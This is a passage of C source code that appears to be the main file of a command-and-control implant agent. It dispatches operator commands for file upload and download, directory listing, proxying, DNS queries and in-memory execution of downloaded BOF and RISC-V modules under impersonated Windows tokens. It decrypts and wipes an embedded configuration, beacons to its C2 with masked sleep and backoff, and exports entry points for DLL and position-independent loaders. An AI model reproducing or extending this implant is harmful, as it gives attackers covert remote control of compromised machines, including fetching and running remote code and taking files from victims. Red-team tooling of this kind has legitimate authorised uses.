#if C2_AGENT_ENABLE_BOF && (C2_PLATFORM_WINDOWS || defined(__x86_64__))
  execute_bof(s, mem, bof, bof_len, "go", args, 2, NULL, out);
#elif C2_AGENT_ENABLE_RVVM
  size_t packed_cap = 4;
  for (size_t i = 0; i < 2; i++)
    packed_cap += 8 + args[i].len * 4;
  uint8_t *packed = (uint8_t *)malloc(packed_cap);
  size_t packed_len = 0;
  if (packed == NULL ||
      c2_bof_pack_args(args, 2, packed, packed_cap, &packed_len) != C2_OK) {
    free(packed);
    free(bof);
    obuf_append_lit(out, "proxy_start: out of memory\n");
    return;
  }
  execute_rv(s, mem, bof, bof_len, packed, packed_len, NULL, out);
  free(packed);
#else
  obuf_append_lit(out, "proxy_start: built without module support\n");
#endif
  free(bof);
}
#endif /* C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM */

/* `!ls_dir --path <dir>`: native operator path completion. This is an
 * internal API, not a BOF, so a shell user typing a path never downloads and
 * runs a COFF object. */
static void run_ls_dir(const c2_str_list *cmd, obuf *out) {
  char path[C2_PATH_MAX] = "";
  c2_cmd_pick_flag(cmd, "--path", path, sizeof(path));
  if (path[0] == '\0')
    c2_cmd_pick_flag(cmd, "--dst", path, sizeof(path));
  if (path[0] == '\0')
    snprintf(path, sizeof(path), ".");

  uint8_t *cbor = NULL;
  size_t cbor_len = 0;
  c2_status st = c2_fs_ls_dir_cbor(path, &cbor, &cbor_len);
  if (st == C2_OK && cbor != NULL) {
    obuf_append(out, (const char *)cbor, cbor_len);
  } else {
    static const char msg[] = "ls_dir failed\n";
    obuf_append(out, msg, sizeof(msg) - 1);
  }
  free(cbor);
}

/* `!stat --path <path>`: native file-transfer sizing metadata. */
static void run_stat(const c2_str_list *cmd, obuf *out) {
  char path[C2_PATH_MAX] = "";
  c2_cmd_pick_flag(cmd, "--path", path, sizeof(path));
  if (path[0] == '\0')
    c2_cmd_pick_flag(cmd, "--dst", path, sizeof(path));
  if (path[0] == '\0') {
    static const char msg[] = "stat: missing path\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  uint8_t *cbor = NULL;
  size_t cbor_len = 0;
  c2_status st = c2_fs_stat_cbor(path, &cbor, &cbor_len);
  if (st == C2_OK && cbor != NULL) {
    obuf_append(out, (const char *)cbor, cbor_len);
  } else {
    static const char msg[] = "stat failed\n";
    obuf_append(out, msg, sizeof(msg) - 1);
  }
  free(cbor);
}

#if C2_PLATFORM_WINDOWS
static int module_token_begin(const c2_module_context *ctx, obuf *out) {
  char err[192] = {0};
  if (c2_win_token_context_begin(ctx->token, ctx->session_user, ctx->ticket,
                                 err, sizeof(err)) != 0) {
    obuf_printf(out, "token impersonation failed: %s\n",
                err[0] != '\0' ? err : "unknown error");
    return -1;
  }
  return 0;
}
#endif

#if C2_AGENT_ENABLE_BOF
static int module_type_is_object(const char *type) {
  uint32_t h = 2166136261u;
  size_t n = 0;
  if (type == NULL) {
    return 0;
  }
  for (; type[n] != '\0'; n++) {
    unsigned char c = (unsigned char)type[n];
    if (c >= 'A' && c <= 'Z') {
      c = (unsigned char)(c + 32);
    }
    h ^= c;
    h *= 16777619u;
  }
  return n == 4 && h == 0xec2cdb4fu;
}
#endif

#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM

/* `!custom_module --mod_name X --type coff --file_to_download Y.gz
 * --checksum <sha256> --invocation <base64 CBOR>`: the C2's module dispatch.
 * Download + verify + decompress the payload, decode the invocation, run the
 * payload in memory. */
static void run_custom_module(c2_agent_session *s, c2_memfile *mem,
                              const c2_str_list *cmd, obuf *out) {
  char mod_name[128] = "";
  char type[32] = "";
  char file[512] = "";
  char checksum[128] = "";
  char dep_checksum[128] = "";
  c2_cmd_pick_flag(cmd, "--mod_name", mod_name, sizeof(mod_name));
  c2_cmd_pick_flag(cmd, "--type", type, sizeof(type));
  c2_cmd_pick_flag(cmd, "--file_to_download", file, sizeof(file));
  c2_cmd_pick_flag(cmd, "--checksum", checksum, sizeof(checksum));
  c2_cmd_pick_flag(cmd, "--dep_checksum", dep_checksum, sizeof(dep_checksum));

  size_t inv_cap = 256u * 1024u;
  char *invocation = (char *)malloc(inv_cap);
  if (invocation == NULL) {
    obuf_append_lit(out, "custom_module: out of memory\n");
    return;
  }
  c2_cmd_pick_flag(cmd, "--invocation", invocation, inv_cap);

  int supported = 0;
#if C2_AGENT_ENABLE_BOF
  if (module_type_is_object(type))
    supported = 1;
#endif
#if C2_AGENT_ENABLE_RVVM
  if (c2_str_eq_ci(type, "rv"))
    supported = 1;
#endif
  if (!supported) {
    obuf_append_lit(out, "custom_module: unsupported module type\n");
    free(invocation);
    return;
  }
  if (file[0] == '\0' || invocation[0] == '\0') {
    obuf_append_lit(out, "custom_module: missing args\n");
    free(invocation);
    return;
  }

  /* The C2 hashes the hosted archive, so the digest is checked before the
   * payload is unwrapped. A cached object is keyed by the same digest. */
  uint8_t *obj = NULL;
  size_t obj_len = 0;
  char fetch_err[128] = {0};
  c2_status st =
      c2_module_cache_fetch(s, mem, file, checksum, c2_fetch_payload, &obj,
                            &obj_len, fetch_err, sizeof(fetch_err));
  if (st != C2_OK) {
    TRACE("[agent] custom_module: fetch %s failed: %d\n", file, st);
    obuf_printf(out, "custom_module: %s\n",
                fetch_err[0] != '\0' ? fetch_err : "download failed");
    free(invocation);
    return;
  }

  c2_module_context ctx;
  st = c2_module_context_parse(invocation, strlen(invocation), &ctx);
  if (st != C2_OK) {
    obuf_append_lit(out, "custom_module: bad invocation\n");
    free(obj);
    free(invocation);
    return;
  }

  size_t tokbuf_cap = 64u * 1024u;
  char *tokbuf = (char *)malloc(tokbuf_cap);
  if (tokbuf == NULL) {
    obuf_append_lit(out, "custom_module: out of memory\n");
    free(obj);
    free(invocation);
    return;
  }

#if C2_AGENT_ENABLE_RVVM
  if (c2_str_eq_ci(type, "rv")) {
    /* An rv payload is a static RV32 musl executable; the guest entry shim
     * calls the BOF. */
    char export_name[64] = "";
    c2_str tokens[64];
    size_t tokenc = 0;
    size_t tokbuf_used = 0;
    st = c2_coff_invocation_parse(invocation, strlen(invocation), export_name,
                                  sizeof(export_name), tokens, &tokenc,
                                  sizeof(tokens) / sizeof(tokens[0]), tokbuf,
                                  tokbuf_cap, &tokbuf_used);
    free(invocation);
    if (st != C2_OK) {
      obuf_append_lit(out, "custom_module: bad invocation\n");
      free(tokbuf);
      free(obj);
      return;
    }

    size_t packed_cap = 4;
    for (size_t i = 0; i < tokenc; i++)
      packed_cap += 8 + tokens[i].len * 4;
    uint8_t *packed = (uint8_t *)malloc(packed_cap);
    size_t packed_len = 0;
    if (packed == NULL) {
      st = C2_ERR_NOMEM;
    } else if (tokenc > 0) {
      st = c2_bof_pack_args(tokens, tokenc, packed, packed_cap, &packed_len);
    } else {
      memset(packed, 0, 4);
      packed_len = 4;
    }
    if (st != C2_OK) {
      obuf_append_lit(out, "custom_module: bad invocation\n");
      free(packed);
      free(tokbuf);
      free(obj);
      return;
    }
    TRACE("[agent] custom_module %s: rv module %zu args\n", mod_name, tokenc);
#if C2_PLATFORM_WINDOWS
    if (module_token_begin(&ctx, out) != 0) {
      free(packed);
      free(tokbuf);
      free(obj);
      return;
    }
#endif
    execute_rv(s, mem, obj, obj_len, packed, packed_len, dep_checksum, out);
#if C2_PLATFORM_WINDOWS
    c2_win_token_context_end();
#endif
    free(packed);
    free(tokbuf);
    free(obj);
    return;
  }
#endif

#if C2_AGENT_ENABLE_BOF
  if (module_type_is_object(type)) {
    char export_name[64] = "go";
    c2_str tokens[64];
    size_t tokenc = 0;
    size_t tokbuf_used = 0;
    st = c2_coff_invocation_parse(invocation, strlen(invocation), export_name,
                                  sizeof(export_name), tokens, &tokenc,
                                  sizeof(tokens) / sizeof(tokens[0]), tokbuf,
                                  tokbuf_cap, &tokbuf_used);
    free(invocation);
    if (st != C2_OK) {
      obuf_append_lit(out, "custom_module: bad invocation\n");
      free(tokbuf);
      free(obj);
      return;
    }
    TRACE("[agent] custom_module %s: %zu args export=%s\n", mod_name, tokenc,
          export_name);
#if C2_PLATFORM_WINDOWS
    if (module_token_begin(&ctx, out) != 0) {
      free(tokbuf);
      free(obj);
      return;
    }
#endif
    execute_bof(s, mem, obj, obj_len, export_name, tokens, tokenc, dep_checksum,
                out);
#if C2_PLATFORM_WINDOWS
    c2_win_token_context_end();
#endif
    free(tokbuf);
    free(obj);
    return;
  }
#endif

  /* Unreachable: the type was validated above. */
  free(invocation);
  free(tokbuf);
  free(obj);
  obuf_append_lit(out, "custom_module: unsupported module type\n");
}

#endif

static void dispatch(const c2_msgtun *m, c2_agent_session *s, c2_memfile *mem,
                     obuf *out) {
  if (m->cmd_slice.count == 0)
    return;

  /* Command names may arrive C2-prefixed ("!stat", "!ls_dir"); strip the '!'
   * so one handler covers both the core and C2 spellings. */
  c2_str name = m->cmd_slice.items[0];
  if (name.ptr != NULL && name.len > 0 && name.ptr[0] == '!') {
    name.ptr++;
    name.len--;
  }

  if (cmd_eq(name, "download") || cmd_eq(name, "put")) {
    /* An operator upload is the module-payload fetch with a destination. */
    run_download(s, mem, &m->cmd_slice, out);
  } else if (cmd_eq(name, "get")) {
    /* Operator download: stream a file back over the FTP route, or list a
     * directory for the operator to fetch file by file. */
    run_get(s, &m->cmd_slice, out);
  } else if (cmd_eq(name, "ls_dir")) {
    run_ls_dir(&m->cmd_slice, out);
  } else if (cmd_eq(name, "stat")) {
    run_stat(&m->cmd_slice, out);
  } else if (cmd_eq(name, "set_sleep")) {
    run_set_sleep(&m->cmd_slice, out);
  } else if (cmd_eq(name, "proxy_tune")) {
    run_proxy_tune(&m->cmd_slice, out);
  } else if (cmd_eq(name, "dns_query")) {
    run_dns_query(&m->cmd_slice, out);
#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
  } else if (cmd_eq(name, "proxy_start")) {
    run_proxy_start(s, mem, &m->cmd_slice, out);
  } else if (cmd_eq(name, "custom_module")) {
    run_custom_module(s, mem, &m->cmd_slice, out);
#endif
  } else {
    obuf_append_lit(out, "unsupported command\n");
  }
}

/* ------------------------------------------------------------------------- */
/* Job workers */
/* ------------------------------------------------------------------------- */

typedef struct {
  c2_agent_session *s;
  c2_memfile *mem;
  c2_secureconn *msg;
  char *job_id;
  size_t job_id_len;
  c2_str *words;
  size_t word_count;
  c2_str_list cmd_slice;
} c2_job_ctx;

#define C2_JOB_MAX_ID 4096u
#define C2_JOB_MAX_WORDS 4096u
#define C2_JOB_MAX_WORD (1024u * 1024u)

static atomic_flag g_dispatch_lock = ATOMIC_FLAG_INIT;
static atomic_int g_active_jobs;

static void job_free(c2_job_ctx *job) {
  if (job == NULL)
    return;
  for (size_t i = 0; i < job->word_count; i++)
    free((void *)job->words[i].ptr);
  free(job->words);
  free(job->job_id);
  free(job);
}

static c2_job_ctx *job_copy(const c2_msgtun *m, c2_agent_session *s,
                            c2_memfile *mem, c2_secureconn *msg) {
  if (m == NULL || s == NULL || mem == NULL || msg == NULL)
    return NULL;
  c2_job_ctx *job = (c2_job_ctx *)calloc(1, sizeof(*job));
  if (job == NULL)
    return NULL;
  if (m->job_id.len > C2_JOB_MAX_ID || m->cmd_slice.count > C2_JOB_MAX_WORDS)
    goto fail;
  if (m->cmd_slice.count > 0 && m->cmd_slice.items == NULL)
    goto fail;
  job->s = s;
  job->mem = mem;
  job->msg = msg;
  job->job_id_len = m->job_id.len;
  job->job_id = (char *)malloc(m->job_id.len + 1);
  if (job->job_id == NULL)
    goto fail;
  if (m->job_id.len > 0)
    memcpy(job->job_id, m->job_id.ptr, m->job_id.len);
  job->job_id[m->job_id.len] = '\0';

  job->word_count = m->cmd_slice.count;
  if (job->word_count > 0) {
    job->words = (c2_str *)calloc(job->word_count, sizeof(c2_str));
    if (job->words == NULL)
      goto fail;
    for (size_t i = 0; i < job->word_count; i++) {
      c2_str w = m->cmd_slice.items[i];
      if (w.len > C2_JOB_MAX_WORD || (w.len > 0 && w.ptr == NULL))
        goto fail;
      char *copy = (char *)malloc(w.len + 1);
      if (copy == NULL)
        goto fail;
      if (w.len > 0)
        memcpy(copy, w.ptr, w.len);
      copy[w.len] = '\0';
      job->words[i] = c2_str_of(copy, w.len);
    }
  }
  job->cmd_slice.items = job->words;
  job->cmd_slice.count = job->word_count;
  job->cmd_slice.cap = job->word_count;
  return job;

fail:
  job_free(job);
  return NULL;
}

static int is_dns_query_cmd(const c2_str_list *cmd) {
  if (cmd == NULL || cmd->count == 0)
    return 0;
  c2_str name = cmd->items[0];
  if (name.ptr != NULL && name.len > 0 && name.ptr[0] == '!') {
    name.ptr++;
    name.len--;
  }
  return cmd_eq(name, "dns_query");
}

static void *job_worker(void *arg) {
  c2_job_ctx *job = (c2_job_ctx *)arg;
  if (job == NULL)
    return NULL;
  c2_msgtun m;
  memset(&m, 0, sizeof(m));
  m.job_id = c2_str_of(job->job_id, job->job_id_len);
  m.cmd_slice = job->cmd_slice;

  obuf out = {0};
  if (is_dns_query_cmd(&m.cmd_slice)) {
    /* Network-only DNS lookups must not hold the dispatch spinlock across
     * blocking UDP/DoH I/O while parallel SOCKS5 queries arrive. */
    run_dns_query(&m.cmd_slice, &out);
    while (atomic_flag_test_and_set_explicit(&g_dispatch_lock,
                                             memory_order_acquire))
      ;
    (void)c2_session_send_result(job->s, job->msg, m.job_id, &m.cmd_slice,
                                 (const uint8_t *)out.p, out.len);
    atomic_flag_clear_explicit(&g_dispatch_lock, memory_order_release);
  } else {
    while (atomic_flag_test_and_set_explicit(&g_dispatch_lock,
                                             memory_order_acquire))
      ;
    dispatch(&m, job->s, job->mem, &out);
    (void)c2_session_send_result(job->s, job->msg, m.job_id, &m.cmd_slice,
                                 (const uint8_t *)out.p, out.len);
    atomic_flag_clear_explicit(&g_dispatch_lock, memory_order_release);
  }

  free(out.p);
  job_free(job);
  atomic_fetch_sub_explicit(&g_active_jobs, 1, memory_order_release);
  return NULL;
}

/* ------------------------------------------------------------------------- */
/* main */
/* ------------------------------------------------------------------------- */

static int agent_run(void) {
  TRACE("[agent] start\n");
#ifdef C2_PLATFORM_WINDOWS
  if (c2_win_api_init() != 0) {
    TRACE("[agent] windows api resolve failed\n");
    return 1;
  }
#endif
  c2_crypto_backend *be = c2_crypto_open();
  if (be == NULL) {
    TRACE("[agent] no crypto backend\n");
    return 1;
  }

  uint8_t plain[16384];
  size_t plain_len = 0;
  c2_str config_key = c2_str_of((const char *)c2_config_key, c2_config_key_len);
  if (config_key.len == 0) {
    TRACE("[agent] no config key\n");
    return 1;
  }
  c2_status st = c2_config_decrypt(be, config_key, c2_embedded_config,
                                   c2_embedded_config_len, plain, sizeof(plain),
                                   &plain_len);
  if (st != C2_OK) {
    TRACE("[agent] config decrypt failed: %d\n", st);
    return 1;
  }
  TRACE("[agent] config decrypted: %zu bytes\n", plain_len);
  c2_platform_wipe_rodata((void *)c2_config_key, c2_config_key_len);
  c2_platform_wipe_rodata((void *)c2_embedded_config, c2_embedded_config_len);
  c2_str magic = c2_str_of((const char *)c2_magic_string, c2_magic_string_len);

  c2_agent_config cfg;
  memset(&cfg, 0, sizeof(cfg));
  CborParser parser;
  CborValue it;
  if (cbor_parser_init(plain, plain_len, 0, &parser, &it) != CborNoError) {
    TRACE("[agent] cbor init failed\n");
    return 1;
  }
  if ((st = c2_agent_config_decode(&it, &cfg)) != C2_OK) {
    TRACE("[agent] config decode failed: %d\n", st);
    return 1;
  }
  cfg.magic_string = magic;
  g_runtime_cfg = &cfg;
  if (agent_kill_date_reached(&cfg)) {
    TRACE("[agent] kill date reached\n");
    return 0;
  }
  /* The stager maps a mask entry point beside the agent; probe it
   * unconditionally. Non-stager launches fail validation and keep normal
   * sleep behavior. */
  (void)c2_stager_mask_bind();
  TRACE("[agent] cfg host=%.*s http_port=%.*s mode=%.*s\n",
        (int)cfg.cc_address.len, cfg.cc_address.ptr, (int)cfg.cc_http_port.len,
        cfg.cc_http_port.ptr, (int)cfg.c2_channel_mode.len,
        cfg.c2_channel_mode.ptr);

  /* A supervising stager caches the identity scalar across recycled children:
   * the C2 pins the public key at first check-in and rejects a changed key. */
  uint8_t restored_priv[C2_AGENT_KEY_LEN];
  uint8_t restored_pub[C2_P256_PUB_BYTES];
  int have_restored = 0;
  if (cfg.is_run_by_stager && c2_agent_identity_supervisor_present()) {
    int r = c2_agent_identity_import(be, restored_priv, restored_pub);
    if (r > 0)
      have_restored = 1;
  }

  c2_transport transport = c2_transport_create(&cfg);
  c2_agent_session s;
  if ((st = c2_session_init(&s, be, transport, &cfg,
                            have_restored ? restored_priv : NULL)) != C2_OK) {
    TRACE("[agent] session init failed: %d\n", st);
    return 1;
  }
  if (have_restored)
    c2_session_set_identity_pub(&s, restored_pub);
  if (cfg.is_run_by_stager)
    c2_agent_identity_export(s.agent_priv);
  c2_secure_zero(restored_priv, sizeof(restored_priv));
  c2_secure_zero(restored_pub, sizeof(restored_pub));
  /* The PSK is derived in c2_session_init; the build secret is not needed
   * after this point. */
  c2_platform_wipe_rodata((void *)c2_magic_string, c2_magic_string_len);
  cfg.magic_string = c2_str_of(NULL, 0);
  TRACE("[agent] session init ok\n");

  /* In-memory file cache (memfs): entries are gzip-compressed and
   * AES-GCM-encrypted with the build config's file password. */
  c2_memfile mem;
  c2_memfile_init(&mem, be, cfg.password, C2_MEMFILE_DEFAULT_MAX_BYTES);

  /* Host facts for the check-in body, mirroring the Go agent's
   * GatherSystemDetails (identity, OS/arch/kernel, user, process, uptime,
   * IPs, memfs listing, transport label). */
  c2_agent_info info;
  c2_sysinfo_store sysinfo;
  if ((st = c2_gather_agent_info(&info, &cfg, &mem, c2_build_version,
                                 &sysinfo)) != C2_OK) {
    TRACE("[agent] gather info failed: %d\n", st);
    return 1;
  }
  /* Check in once, then beacon on the message route. A short read window
   * means an idle agent closes the tunnel and masks instead of being pinned
   * by the C2's 35-70s HTTP long-poll. Commands issued while it sleeps are
   * queued by the C2 and delivered by the next hello. */
  atomic_int need_checkin = 1;
  unsigned failures = 0;
  g_need_checkin = &need_checkin;
  unsigned initial_delay = c2_initial_delay_seconds(be, &cfg);
  if (initial_delay > 0) {
    initial_delay =
        c2_bt_kill_date_cap(initial_delay, cfg.kill_date, (int64_t)time(NULL));
    if (initial_delay == 0) {
      TRACE("[agent] kill date reached\n");
      return 0;
    }
    TRACE("[agent] initial delay: %us\n", initial_delay);
    /* Not agent_sleep: a stager-run agent must not take the no-mask exit path
     * before it has ever checked in. */
    c2_platform_sleep_ms(initial_delay * 1000u);
  }
  for (;;) {
    if (agent_kill_date_reached(&cfg)) {
      TRACE("[agent] kill date reached, exiting\n");
      return 0;
    }
    if (atomic_load_explicit(&need_checkin, memory_order_acquire)) {
      /* Every agent decides its own removal deadline. The C2 never probes it
       * while the agent sleeps; it keeps the record until this deadline. It is
       * recomputed from the current profile so a pivot tuning is reported. */
      {
        int64_t grace = cfg.offline_grace;
        if (grace <= 0) {
          int32_t pw = __atomic_load_n(&cfg.poll_window, __ATOMIC_RELAXED);
          int32_t window = pw > 0 ? pw : C2_DEFAULT_POLL_WINDOW;
          unsigned interval = c2_poll_interval_seconds(&cfg);
          grace = (int64_t)interval + window + interval / 2;
        }
        info.has_offline_grace = 1;
        info.offline_grace = grace;
      }
      if ((st = c2_session_checkin(&s, &info)) != C2_OK) {
        TRACE("[agent] checkin failed: %d\n", st);
        failures++;
        if (!agent_wait(&cfg, c2_backoff_sleep_seconds(be, &cfg, failures)))
          return 0;
        continue;
      }
      TRACE("[agent] checkin ok\n");
      atomic_store_explicit(&need_checkin, 0, memory_order_release);
      failures = 0;
      if (agent_kill_date_reached(&cfg))
        return 0;
    }

    c2_secureconn msg;
    if ((st = c2_session_open_route(&s, cfg.routes.msg, c2_str_lit(""),
                                    &msg)) != C2_OK) {
      TRACE("[agent] msg route open failed: %d\n", st);
      atomic_store_explicit(&need_checkin, 1, memory_order_release);
      failures++;
      if (!agent_wait(&cfg, c2_backoff_sleep_seconds(be, &cfg, failures)))
        return 0;
      continue;
    }
    if ((st = c2_session_hello(&s, &msg, 1)) != C2_OK) {
      TRACE("[agent] hello failed: %d\n", st);
      c2_secureconn_close(&msg);
      atomic_store_explicit(&need_checkin, 1, memory_order_release);
      failures++;
      if (!agent_wait(&cfg, c2_backoff_sleep_seconds(be, &cfg, failures)))
        return 0;
      continue;
    }
    TRACE("[agent] hello sent\n");
    if (agent_kill_date_reached(&cfg)) {
      c2_secureconn_close(&msg);
      return 0;
    }

    int tunnel_failed = 0;
    for (;;) {
      if (agent_kill_date_reached(&cfg)) {
        c2_secureconn_close(&msg);
        return 0;
      }
      c2_msgtun m;
      memset(&m, 0, sizeof(m));
      int is_job = 0;
      if ((st = c2_session_read(&s, &msg, &m, &is_job)) != C2_OK) {
        if (st == C2_ERR_TIMEOUT) {
          TRACE("[agent] idle poll window elapsed, sleeping\n");
          failures = 0;
          break;
        }
        TRACE("[agent] read failed: %d\n", st);
        tunnel_failed = 1;
        break;
      }
      if (!is_job)
        continue;
      if (agent_kill_date_reached(&cfg)) {
        c2_secureconn_close(&msg);
        return 0;
      }
      TRACE("[agent] job received\n");

      /* Run every job on a detached worker: the tunnel keeps reading commands
       * while a module executes, and one dispatch lock keeps the shared memfs
       * single-writer. If the platform has no threads, run inline. */
      c2_job_ctx *job = job_copy(&m, &s, &mem, &msg);
      if (job != NULL) {
        atomic_fetch_add_explicit(&g_active_jobs, 1, memory_order_acq_rel);
        if (c2_platform_thread_start(job_worker, job) == 0)
          continue;
        atomic_fetch_sub_explicit(&g_active_jobs, 1, memory_order_release);
        job_free(job);
      }

      obuf out = {0};
      while (atomic_flag_test_and_set_explicit(&g_dispatch_lock,
                                               memory_order_acquire))
        ;
      dispatch(&m, &s, &mem, &out);
      (void)c2_session_send_result(&s, &msg, m.job_id, &m.cmd_slice,
                                   (const uint8_t *)out.p, out.len);
      atomic_flag_clear_explicit(&g_dispatch_lock, memory_order_release);
      free(out.p);
    }

    /* Workers send on `msg`; do not close it underneath them. */
    while (atomic_load_explicit(&g_active_jobs, memory_order_acquire) > 0)
      c2_platform_sleep_ms(10);
    c2_secureconn_close(&msg);
    unsigned sleep_secs;
    if (tunnel_failed) {
      atomic_store_explicit(&need_checkin, 1, memory_order_release);
      failures++;
      sleep_secs = c2_backoff_sleep_seconds(be, &cfg, failures);
    } else {
      sleep_secs = c2_poll_sleep_seconds(be, &cfg);
    }
    TRACE("[agent] masked sleep\n");
    if (!agent_wait(&cfg, sleep_secs))
      return 0;
  }
}

/*
 * Linux: exported so a shared-object build (and malasada's raw PIC) can resolve
 * the entry from .dynsym; the agent is built with -fvisibility=hidden.
 * Windows: the DLL exports Run for in-memory or LoadLibrary callers, and main
 * for c-shared-style producers such as crystal_pack that run DllMain and then
 * call the exported main. Both entries block for the life of the agent, so a
 * loader must call one of them on its own thread.
 */
#if defined(_WIN32) && defined(C2_AGENT_DLL_EXPORTS)
__declspec(dllexport) int __cdecl main(void) {
#else
__attribute__((visibility("default"))) int main(void) {
#endif
  return agent_run();
}

#if defined(_WIN32) && defined(C2_AGENT_DLL_EXPORTS)
__declspec(dllexport) int __cdecl Run(void) {
  return agent_run();
}
#endif

/* Crystal Palace PICO entry. The loader calls it at the PICO entry address. */
#if defined(C2_AGENT_PICO)
void go(void *arg) {
  (void)arg;
  agent_run();
}
#endif
